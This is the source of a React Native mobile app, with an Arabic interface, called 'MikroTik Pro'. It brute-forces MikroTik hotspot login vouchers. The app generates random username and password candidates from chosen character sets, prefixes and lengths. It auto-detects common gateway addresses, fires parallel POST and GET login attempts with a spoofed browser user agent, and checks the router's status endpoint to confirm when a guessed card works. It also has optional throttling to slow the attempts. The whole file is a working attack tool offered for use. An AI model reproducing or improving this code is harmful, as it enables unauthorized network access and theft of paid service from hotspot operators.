import React, { useState, useRef } from 'react';
import { SafeAreaView, Text, View, StyleSheet, TextInput, TouchableOpacity, ScrollView, Switch, Vibration, Alert, Modal } from 'react-native';
import { WebView } from 'react-native-webview';

const STATUS_PATH = "/status?var=callBack";
const FRESH_UPTIME_SECONDS = 15;
const USER_AGENT = "Mozilla/5.0 (Linux; Android 10; SM-G973F) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36";

const CustomSlider = ({ value, min, max, step, onChange, display }) => (
  <View style={{ flexDirection: 'row', alignItems: 'center', marginVertical: 10 }}>
    <TouchableOpacity style={styles.sliderBtn} onPress={() => onChange(Math.max(min, Math.round((value - step) * 10) / 10))}>
      <Text style={styles.sliderBtnText}>-</Text>
    </TouchableOpacity>
    <Text style={styles.sliderValue}>{display}</Text>
    <TouchableOpacity style={styles.sliderBtn} onPress={() => onChange(Math.min(max, Math.round((value + step) * 10) / 10))}>
      <Text style={styles.sliderBtnText}>+</Text>
    </TouchableOpacity>
  </View>
);

export default function App() {
  const [url, setUrl] = useState('http://t.net/login');
  const [networkName, setNetworkName] = useState('my_network');
  
  const [networkType, setNetworkType] = useState('1');
  const [charSet, setCharSet] = useState('1');
  const [length, setLength] = useState('4');
  const [prefix, setPrefix] = useState('');
  const [suffix, setSuffix] = useState('');
  const [allowedDigits, setAllowedDigits] = useState('');
  
  const [attempts, setAttempts] = useState('100');
  const [parallel, setParallel] = useState(5);
  const [waitDelay, setWaitDelay] = useState(0.5);
  const [isRelaxMode, setIsRelaxMode] = useState(false);
  
  const [logs, setLogs] = useState('التطبيق جاهز...');
  const [isRunning, setIsRunning] = useState(false);
  const [isPaused, setIsPaused] = useState(false);
  const [foundCards, setFoundCards] = useState([]);
  const [last8, setLast8] = useState([]);
  const [progress, setProgress] = useState(0);
  const [showDevTools, setShowDevTools] = useState(false);
  const [testCard, setTestCard] = useState('');
  
  const [showBrowser, setShowBrowser] = useState(false);
  const [browserUrl, setBrowserUrl] = useState('');

  const stopRef = useRef(false);
  const pauseRef = useRef(false);
  const historyRef = useRef(new Set());
  const totalAttemptsRef = useRef(0);

  const getChars = (type, allowed) => {
    if (allowed && allowed.trim() !== '') return allowed.trim();
    if (type === '1') return "0123456789";
    if (type === '2') return "abcdefghijklmnopqrstuvwxyz";
    return "1234567890abcdefghijklmnopqrstuvwxyz";
  };

  const generateString = (chars, len) => {
    if (chars === "0123456789") {
      const max = Math.pow(10, len) - 1;
      const num = Math.floor(Math.random() * (max + 1));
      return String(num).padStart(len, '0');
    } else {
      let res = "";
      let c = chars;
      while (c.length < len) c += chars;
      for (let i = 0; i < len; i++) res += c.charAt(Math.floor(Math.random() * c.length));
      return res;
    }
  };

  const generateVoucher = () => {
    for (let a = 0; a < 100; a++) {
      const uLen = (parseInt(length) || 4) - (prefix.length + suffix.length);
      const uChars = getChars(charSet, allowedDigits);
      const userBody = generateString(uChars, uLen > 0 ? uLen : 1);
      const username = prefix + userBody + suffix;
      let password = "";
      if (networkType === '2') password = username;
      else if (networkType === '3') {
        const pLen = (parseInt(length) || 4) - (prefix.length + suffix.length);
        const pChars = getChars(charSet, '');
        const passBody = generateString(pChars, pLen > 0 ? pLen : 1);
        password = prefix + passBody + suffix;
      }
      const key = `${username}|${password}`;
      if (!historyRef.current.has(key)) {
        historyRef.current.add(key);
        return { username, password };
      }
    }
    return null;
  };

  const isLoggedIn = (st) => {
    if (!st) return false;
    const val = st.logged_in;
    return val === true || val === 'true' || val === '1' || val === 'yes' || val === 'on';
  };

  const parseUptime = (s) => {
    if (!s) return -1;
    const cleanStr = String(s).replace(/\s+/g, '');
    const m = cleanStr.match(/^(?:(\d+)d)?(?:(\d+)h)?(?:(\d+)m)?(?:(\d+)s)?$/);
    if (!m) return -1;
    return (parseInt(m[1]||0) * 86400) + (parseInt(m[2]||0) * 3600) + (parseInt(m[3]||0) * 60) + parseInt(m[4]||0);
  };

  const getStatus = async (baseUrl, cookieStr) => {
    try {
      const headers = { 'Accept': 'application/json', 'User-Agent': USER_AGENT };
      if (cookieStr) headers['Cookie'] = cookieStr;
      
      const res = await fetch(baseUrl + STATUS_PATH, { headers });
      const text = await res.text();
      const s = text.indexOf('{'), e = text.lastIndexOf('}');
      if (s !== -1 && e > s) {
        try { return JSON.parse(text.substring(s, e + 1)); } catch(err) { return null; }
      }
      return null;
    } catch { return null; }
  };

  // 🌟 المحرك المحدث (يدعم الكوكيز يدوياً ويجرب POST و GET)
  const checkVoucher = async (voucher, baseUrl) => {
    const { username, password } = voucher;
    const before = await getStatus(baseUrl);
    const beforeActive = isLoggedIn(before);
    const beforeUptime = before ? parseUptime(before.uptime) : -1;

    let sessionCookie = `username=${username}; password=${password}`;

    try {
      const res = await fetch(baseUrl + '/login', {
        method: 'POST',
        headers: { 
          'Content-Type': 'application/x-www-form-urlencoded',
          'User-Agent': USER_AGENT,
          'Cookie': sessionCookie,
          'Referer': baseUrl + '/login'
        },
        body: `username=${encodeURIComponent(username)}&password=${encodeURIComponent(password)}&dst=${encodeURIComponent(baseUrl + '/')}&popup=true`
      });
      const setCookie = res.headers.get('set-cookie');
      if (setCookie) sessionCookie += '; ' + setCookie;
    } catch (e) {}

    const checks = [0, 150, 400];
    for (let i = 0; i < checks.length; i++) {
      if (i > 0) await new Promise(r => setTimeout(r, checks[i] - checks[i-1]));
      const st = await getStatus(baseUrl, sessionCookie);
      if (!st) continue;
      
      const u = String(st.username || '').trim();
      const nowActive = isLoggedIn(st);
      const nowUptime = parseUptime(st.uptime);
      
      if (u && u === username) return { success: true, status: st };
      if (nowActive && beforeUptime > 30 && nowUptime >= 0 && nowUptime <= FRESH_UPTIME_SECONDS) return { success: true, status: st };
      if (nowActive && !beforeActive && nowUptime >= 0 && nowUptime <= FRESH_UPTIME_SECONDS) return { success: true, status: st };
    }

    try {
      const getUrl = `${baseUrl}/login?username=${encodeURIComponent(username)}&password=${encodeURIComponent(password)}&dst=${encodeURIComponent(baseUrl + '/')}`;
      await fetch(getUrl, {
        method: 'GET',
        headers: { 'User-Agent': USER_AGENT, 'Cookie': sessionCookie, 'Referer': baseUrl + '/login' }
      });
    } catch (e) {}

    await new Promise(r => setTimeout(r, 400));
    const st = await getStatus(baseUrl, sessionCookie);
    if (st) {
      const u = String(st.username || '').trim();
      const nowActive = isLoggedIn(st);
      const nowUptime = parseUptime(st.uptime);
      if (u && u === username) return { success: true, status: st };
      if (nowActive && beforeUptime > 30 && nowUptime >= 0 && nowUptime <= FRESH_UPTIME_SECONDS) return { success: true, status: st };
      if (nowActive && !beforeActive && nowUptime >= 0 && nowUptime <= FRESH_UPTIME_SECONDS) return { success: true, status: st };
    }

    return { success: false, status: null };
  };

  const handleVerify = async () => {
    setLogs("⏳ جاري فحص الشبكة تلقائياً...");
    const targets = ['t.net', '7.7.7.7', '10.0.0.1', '10.5.50.1', '192.168.1.1', '192.168.0.1', '192.168.8.1', '192.168.43.1'];
    
    for (let target of targets) {
      try {
        const testUrl = target.startsWith('http') ? target : `http://${target}`;
        const res = await fetch(testUrl + STATUS_PATH, { headers: { 'Accept': 'application/json', 'User-Agent': USER_AGENT } });
        const text = await res.text();
        if (text.includes('logged_in') || text.includes('uptime') || text.includes('"ip"')) {
          setUrl(`${testUrl}/login`);
          setLogs(`✅ تم اكتشاف شبكة الهوت سبوت بنجاح!\nالرابط: ${testUrl}/login`);
          return;
        }
      } catch (e) {}
    }
    setLogs('⚠️ لم يتم اكتشاف الرابط تلقائياً. أدخله يدوياً (مثال: http://t.net/login)');
  };

  const openBrowser = () => {
    setBrowserUrl(url);
    setShowBrowser(true);
  };

  const testConnection = async () => {
    setLogs("⏳ جاري فحص الرابط الحالي...");
    const baseUrl = url.trim().startsWith('http') ? url.trim().replace('/login', '') : 'http://' + url.trim().replace('/login', '');
    try {
      const res = await fetch(baseUrl + STATUS_PATH, { headers: { 'User-Agent': USER_AGENT }});
      const text = await res.text();
      setLogs(`✅ استجابة الراوتر:\n${text}`);
    } catch (e) {
      setLogs(`❌ فشل الاتصال:\n${e.message}`);
    }
  };

  // 🌟 أداة اختبار كرت واحد
  const testSingleCard = async () => {
    if (!testCard) return setLogs("⚠️ يرجى كتابة كرت صحيح للتجربة أولاً.");
    setLogs(`⏳ جاري تجربة الكرت: ${testCard}...`);
    let baseUrl = url.trim();
    if (!baseUrl.startsWith('http')) baseUrl = 'http://' + baseUrl;
    baseUrl = baseUrl.split('/login')[0];
    
    const res = await checkVoucher({ username: testCard, password: '' }, baseUrl);
    if (res.success) {
      setLogs(`✅ الكرت (${testCard}) صحيح 100%!\nالبيانات: ${JSON.stringify(res.status)}`);
    } else {
      setLogs(`❌ الكرت (${testCard}) فشل. الراوتر لم يتعرف عليه.`);
    }
  };

  const clearHistory = () => {
    historyRef.current.clear();
    totalAttemptsRef.current = 0;
    setFoundCards([]);
    setLast8([]);
    setProgress(0);
    setLogs('تم مسح جميع البيانات والمحاولات بنجاح.');
  };

  const startEngine = async () => {
    if (isRunning) return;
    setIsRunning(true); setIsPaused(false); setFoundCards([]); stopRef.current = false; pauseRef.current = false;
    
    let baseUrl = url.trim();
    if (!baseUrl.startsWith('http')) baseUrl = 'http://' + baseUrl;
    baseUrl = baseUrl.split('/login')[0];
    
    const count = parseInt(attempts) || 100;
    const par = parseInt(parallel) || 5;
    const delayMs = (parseFloat(waitDelay) || 0.5) * 1000;
    
    setLogs(`بدء المحرك...\nعمال: ${par}\nانتظار: ${waitDelay}s`);

    const worker = async () => {
      while (!stopRef.current) {
        if (pauseRef.current) { await new Promise(r => setTimeout(r, 200)); continue; }
        if (totalAttemptsRef.current >= count) break;
        const v = generateVoucher();
        if (!v) { setLogs('استُنفدت الاحتمالات!'); break; }
        
        totalAttemptsRef.current++;
        const n = totalAttemptsRef.current;
        setProgress(Math.round((n / count) * 100));
        setLast8(prev => [{ u: v.username, p: v.password }, ...prev].slice(0, 8));
        
        const res = await checkVoucher(v, baseUrl);
        
        if (res.success) {
          setFoundCards(prev => [...prev, v.username]);
          setLogs(prev => `🎉 الكرت الصحيح: ${v.username}\n` + prev);
          Vibration.vibrate(1000);
          Alert.alert("🎉 كرت صحيح!", `الكرت: ${v.username}`);
          stopRef.current = true;
          break;
        }
        if (isRelaxMode && n % 50 === 0) await new Promise(r => setTimeout(r, 3000));
        await new Promise(r => setTimeout(r, delayMs));
      }
    };
    
    const workers = [];
    for (let i = 0; i < par; i++) workers.push(worker());
    await Promise.all(workers);
    
    setIsRunning(false);
    setLogs(prev => `انتهى. الإجمالي: ${totalAttemptsRef.current}\n` + prev);
  };

  return (
    <SafeAreaView style={styles.container}>
      <ScrollView contentContainerStyle={styles.scroll}>
        <Text style={styles.headerTitle}>MikroTik Pro</Text>
        <Text style={styles.headerSub}>النسخة الحقيقية V14</Text>

        <View style={styles.card}>
          <Text style={styles.cardTitle}>① إعدادات الشبكة</Text>
          <TextInput style={styles.input} value={url} onChangeText={setUrl} placeholder="رابط الدخول" />
          <View style={styles.row}>
            <TouchableOpacity style={styles.btnVerify} onPress={handleVerify}><Text style={styles.btnText}>🔍 تحقق تلقائي</Text></TouchableOpacity>
            <TouchableOpacity style={styles.btnLogin} onPress={openBrowser}><Text style={styles.btnText}>🌐 دخول للصفحة</Text></TouchableOpacity>
          </View>
          <TextInput style={styles.input} value={networkName} onChangeText={setNetworkName} placeholder="اسم الشبكة" />
        </View>

        <View style={styles.card}>
          <Text style={styles.cardTitle}>② نمط الكرت</Text>
          <View style={styles.row}>
            <TouchableOpacity style={[styles.btnSmall, charSet==='1' && styles.btnActive]} onPress={() => setCharSet('1')}><Text style={styles.btnText}>أرقام</Text></TouchableOpacity>
            <TouchableOpacity style={[styles.btnSmall, charSet==='2' && styles.btnActive]} onPress={() => setCharSet('2')}><Text style={styles.btnText}>حروف</Text></TouchableOpacity>
            <TouchableOpacity style={[styles.btnSmall, charSet==='3' && styles.btnActive]} onPress={() => setCharSet('3')}><Text style={styles.btnText}>الاثنين</Text></TouchableOpacity>
          </View>
          <TextInput style={styles.input} value={length} onChangeText={setLength} placeholder="الطول" keyboardType="numeric" />
          <TextInput style={styles.input} value={prefix} onChangeText={setPrefix} placeholder="البداية الثابتة" />
          <TextInput style={styles.input} value={suffix} onChangeText={setSuffix} placeholder="النهاية الثابتة" />
          <TextInput style={styles.input} value={allowedDigits} onChangeText={setAllowedDigits} placeholder="الأرقام المسموحة (مثال: 12345)" />
        </View>

        <View style={styles.card}>
          <Text style={styles.cardTitle}>③ الأداء</Text>
          <Text style={styles.label}>التوازي (1-20)</Text>
          <CustomSlider value={parallel} min={1} max={20} step={1} onChange={setParallel} display={`${parallel}`} />
          <Text style={styles.label}>الانتظار (0.1-2.0s)</Text>
          <CustomSlider value={waitDelay} min={0.1} max={2.0} step={0.1} onChange={setWaitDelay} display={`${waitDelay.toFixed(1)}s`} />
          <TextInput style={styles.input} value={attempts} onChangeText={setAttempts} placeholder="عدد المحاولات" keyboardType="numeric" />
          <View style={styles.row}>
            <Text style={styles.label}>وضع الاسترخاء (3s كل 50)</Text>
            <Switch value={isRelaxMode} onValueChange={setIsRelaxMode} />
          </View>
        </View>

        <View style={styles.row}>
          <TouchableOpacity style={[styles.btn, styles.btnStart]} onPress={startEngine} disabled={isRunning}><Text style={styles.btnText}>▶ ابدأ</Text></TouchableOpacity>
          <TouchableOpacity style={[styles.btn, styles.btnPause]} onPress={() => { setIsPaused(!isPaused); pauseRef.current = !isPaused; }} disabled={!isRunning}><Text style={styles.btnText}>{isPaused ? '▶ استئناف' : '⏸ إيقاف'}</Text></TouchableOpacity>
          <TouchableOpacity style={[styles.btn, styles.btnStop]} onPress={() => { stopRef.current = true; setIsRunning(false); }} disabled={!isRunning}><Text style={styles.btnText}>⏹ إنهاء</Text></TouchableOpacity>
        </View>

        <View style={styles.row}>
          <TouchableOpacity style={[styles.btn, {backgroundColor: '#FF5722'}]} onPress={clearHistory}><Text style={styles.btnText}>🗑 مسح السجل والبيانات</Text></TouchableOpacity>
        </View>

        <View style={styles.progressBg}><View style={[styles.progressFill, {width: `${progress}%`}]} /></View>

        {foundCards.length > 0 && (
          <View style={styles.greenCard}>
            <Text style={styles.greenText}>🎫 الكروت الناجحة:</Text>
            {foundCards.map((c, i) => <Text key={i} style={styles.greenText}>{c}</Text>)}
          </View>
        )}

        <View style={styles.card}>
          <Text style={styles.cardTitle}>⏱ آخر 8 محاولات</Text>
          {last8.map((it, i) => <Text key={i} style={styles.logText}>{it.u} | {it.p || '-'}</Text>)}
        </View>

        <TouchableOpacity style={styles.btnDev} onPress={() => setShowDevTools(!showDevTools)}><Text style={styles.btnText}>🛠 أدوات المطور</Text></TouchableOpacity>
        {showDevTools && (
          <View style={styles.cardLog}>
            <Text style={styles.logText}>المحاولات المخزنة: {historyRef.current.size}</Text>
            
            <TouchableOpacity style={[styles.btnVerify, {marginTop: 10, marginRight: 0}]} onPress={testConnection}>
              <Text style={styles.btnText}>🔍 فحص استجابة الراوتر (JSON)</Text>
            </TouchableOpacity>

            <Text style={[styles.logText, {marginTop: 15}]}>اختبار كرت صحيح (للتأكد):</Text>
            <TextInput style={styles.input} value={testCard} onChangeText={setTestCard} placeholder="اكتب كرتاً تعرف أنه صحيح" />
            <TouchableOpacity style={[styles.btnVerify, {marginRight: 0, backgroundColor: '#00E676'}]} onPress={testSingleCard}>
              <Text style={styles.btnText}>🧪 تجربة الكرت الآن</Text>
            </TouchableOpacity>
          </View>
        )}

        <View style={styles.cardLog}>
          <Text style={styles.cardTitle}>📋 السجل</Text>
          <Text style={styles.logText}>{logs}</Text>
        </View>
      </ScrollView>

      <Modal visible={showBrowser} animationType="slide" onRequestClose={() => setShowBrowser(false)}>
        <SafeAreaView style={{ flex: 1, backgroundColor: '#0B0F19' }}>
          <View style={{ flexDirection: 'row', padding: 10, backgroundColor: '#151C2C' }}>
            <TouchableOpacity style={styles.btnCloseBrowser} onPress={() => setShowBrowser(false)}>
              <Text style={{ color: '#FFF', fontWeight: 'bold' }}>إغلاق المتصفح</Text>
            </TouchableOpacity>
            <Text style={{ color: '#00E5FF', flex: 1, textAlign: 'right', paddingTop: 8 }}>صفحة الدخول</Text>
          </View>
          <WebView source={{ uri: browserUrl }} style={{ flex: 1 }} mixedContentMode="always" javaScriptEnabled={true} domStorageEnabled={true} />
        </SafeAreaView>
      </Modal>

    </SafeAreaView>
  );
}

const styles = StyleSheet.create({
  container: { flex: 1, backgroundColor: '#0B0F19' },
  scroll: { padding: 15 },
  headerTitle: { fontSize: 26, fontWeight: 'bold', color: '#00E5FF', textAlign: 'center', marginTop: 10 },
  headerSub: { fontSize: 14, color: '#8892B0', textAlign: 'center', marginBottom: 20 },
  card: { backgroundColor: '#151C2C', padding: 15, borderRadius: 12, marginBottom: 15, borderWidth: 1, borderColor: '#233148' },
  cardTitle: { color: '#00E5FF', fontSize: 15, marginBottom: 10, fontWeight: 'bold' },
  input: { backgroundColor: '#0B0F19', color: '#FFF', padding: 10, borderRadius: 8, marginBottom: 10, borderWidth: 1, borderColor: '#233148' },
  row: { flexDirection: 'row', justifyContent: 'space-between', marginBottom: 10, alignItems: 'center' },
  btnSmall: { backgroundColor: '#233148', padding: 10, borderRadius: 8, flex: 1, marginHorizontal: 2, alignItems: 'center' },
  btnActive: { backgroundColor: '#00E5FF' },
  btnVerify: { backgroundColor: '#00E5FF', padding: 12, borderRadius: 8, flex: 1, marginRight: 5, alignItems: 'center' },
  btnLogin: { backgroundColor: '#233148', padding: 12, borderRadius: 8, flex: 1, marginLeft: 5, alignItems: 'center' },
  btn: { padding: 15, borderRadius: 8, alignItems: 'center', flex: 1, marginHorizontal: 2 },
  btnStart: { backgroundColor: '#00E676' },
  btnPause: { backgroundColor: '#FFC107' },
  btnStop: { backgroundColor: '#FF1744' },
  btnCloseBrowser: { backgroundColor: '#FF1744', padding: 8, borderRadius: 6, alignItems: 'center', width: 120 },
  btnText: { color: '#000', fontWeight: 'bold', fontSize: 12 },
  label: { color: '#8892B0', marginBottom: 5, fontSize: 13 },
  progressBg: { height: 10, backgroundColor: '#233148', borderRadius: 5, marginVertical: 15, overflow: 'hidden' },
  progressFill: { height: '100%', backgroundColor: '#00E5FF' },
  greenCard: { backgroundColor: '#00E676', padding: 20, borderRadius: 12, marginBottom: 15 },
  greenText: { color: '#000', fontWeight: 'bold', fontSize: 16, marginBottom: 5 },
  cardLog: { backgroundColor: '#0B0F19', padding: 15, borderRadius: 12, marginBottom: 15, borderWidth: 1, borderColor: '#233148', minHeight: 80 },
  logText: { color: '#64FFDA', fontFamily: 'monospace', marginTop: 5, fontSize: 13 },
  btnDev: { backgroundColor: '#233148', padding: 12, borderRadius: 8, alignItems: 'center', marginBottom: 15 },
  sliderBtn: { backgroundColor: '#00E5FF', padding: 8, borderRadius: 6, width: 40, alignItems: 'center' },
  sliderBtnText: { color: '#000', fontWeight: 'bold', fontSize: 16 },
  sliderValue: { color: '#00E5FF', fontWeight: 'bold', fontSize: 16, flex: 1, textAlign: 'center' },
});
